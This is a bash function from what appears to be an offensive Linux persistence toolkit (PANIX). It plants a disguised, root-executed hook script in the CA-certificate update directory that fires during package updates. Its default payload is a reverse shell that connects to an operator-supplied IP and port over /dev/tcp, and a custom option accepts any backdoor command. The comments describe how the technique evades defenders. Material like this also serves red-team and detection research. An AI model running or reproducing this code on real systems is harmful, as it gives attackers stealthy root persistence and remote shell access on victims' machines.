setup_ca_cert_hook() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# CA certificate update hook persistence.
	#
	# Abuses /etc/ca-certificates/update.d/ to execute a payload
	# whenever CA certificates are refreshed via update-ca-certificates.
	#
	# update-ca-certificates runs during:
	#   - Package installations that ship CA certificates
	#   - System updates (apt upgrade often triggers ca-certificates)
	#   - Manual certificate management (adding custom CA certs)
	#   - Fresh installs / cloud-init provisioning
	#
	# This is a "sleeper" persistence technique:
	#   - Only fires when CA certificates are updated
	#   - Runs with root privileges (package manager context)
	#   - Very rarely audited — defenders check cron, systemd, profiles
	#   - Scripts persist indefinitely in this directory
	#   - Blends in with legitimate certificate update hooks
	#
	# Root only: /etc/ca-certificates/update.d/ is owned by root.
	#
	# Primarily Debian/Ubuntu — this directory is part of the
	# ca-certificates package. RHEL/Fedora use update-ca-trust
	# which has a different hook mechanism.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_ca_cert_hook() {
		echo "Usage: ./panix.sh --ca-cert [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --ca-cert --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --ca-cert --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_ca_cert_hook
				exit 0
				;;
			* )
				echo "Invalid option for --ca-cert: $1"
				echo "Try './panix.sh --ca-cert --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/ca-certificates/update.d/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ca-cert --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --ca-cert --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --ca-cert --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --ca-cert --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the hook directory
	# ================================================================

	local hook_dir="/etc/ca-certificates/update.d"

	if [[ ! -d "$hook_dir" ]]; then
		# Check if ca-certificates package is installed
		if command -v update-ca-certificates &>/dev/null; then
			mkdir -p "$hook_dir"
			echo "[*] Created $hook_dir/ (update-ca-certificates is available)"
		elif command -v dpkg &>/dev/null && dpkg -l ca-certificates &>/dev/null 2>&1; then
			mkdir -p "$hook_dir"
			echo "[*] Created $hook_dir/ (ca-certificates package is installed)"
		else
			echo "[-] Error: $hook_dir/ does not exist and update-ca-certificates not found."
			echo "    This technique requires the ca-certificates package (Debian/Ubuntu)."
			echo "    Install it: apt install ca-certificates"
			exit 1
		fi
	else
		echo "[*] Detected CA certificate hook directory: $hook_dir/"
	fi

	# Verify update-ca-certificates is available
	if ! command -v update-ca-certificates &>/dev/null; then
		echo "[!] Warning: update-ca-certificates command not found."
		echo "[!] The hook script will persist but may not be triggered."
	fi

	# ================================================================
	# Step 2: Create the hook script
	# ================================================================
	#
	# Hook scripts in update.d/ are called by update-ca-certificates
	# after the certificate store has been refreshed.
	# They must be executable and should exit 0.
	#
	# Name it to blend with existing hooks (e.g., jks-keystore).

	local hook_script="${hook_dir}/update-cert-signatures"

	cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/sh
# Refresh certificate signature indexes after CA store update.
# Called by update-ca-certificates(8) after processing changes.

set -e
HOOK_HEADER

	cat >> "$hook_script" << HOOK_PAYLOAD
${payload} # PANIX

exit 0
HOOK_PAYLOAD

	chmod 0755 "$hook_script"
	echo "[+] Created CA certificate update hook: $hook_script"

	# ================================================================
	# Step 3: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing hooks in $hook_dir/:"
	if ls "$hook_dir"/* &>/dev/null 2>&1; then
		for hook in "$hook_dir"/*; do
			[[ -f "$hook" ]] && echo "      $(basename "$hook")"
		done
	else
		echo "      (no other hooks)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] CA certificate update hook persistence established!"
	echo "[*] Hook: $hook_script"
	echo ""
	echo "[*] This is a 'sleeper' persistence technique:"
	echo "    - Fires when update-ca-certificates runs"
	echo "    - Runs with root privileges (package manager context)"
	echo "    - Blends in with legitimate certificate management hooks"
	echo ""
	echo "[*] Trigger conditions:"
	echo "    - apt install/upgrade ca-certificates"
	echo "    - apt upgrade (any update that touches ca-certificates)"
	echo "    - dpkg-reconfigure ca-certificates"
	echo "    - Manual: sudo update-ca-certificates"
	echo "    - Cloud-init / provisioning scripts"
	echo ""
	echo "[*] Caveats:"
	echo "    - Only fires during CA certificate updates (not on every boot)"
	echo "    - Primarily Debian/Ubuntu (ca-certificates package)"
	echo "    - Ideal as a supplementary persistence mechanism alongside"
	echo "      always-on techniques"
	echo ""
	echo "[*] To test manually:"
	echo "    sudo update-ca-certificates"
	echo "    or: sudo $hook_script"
}
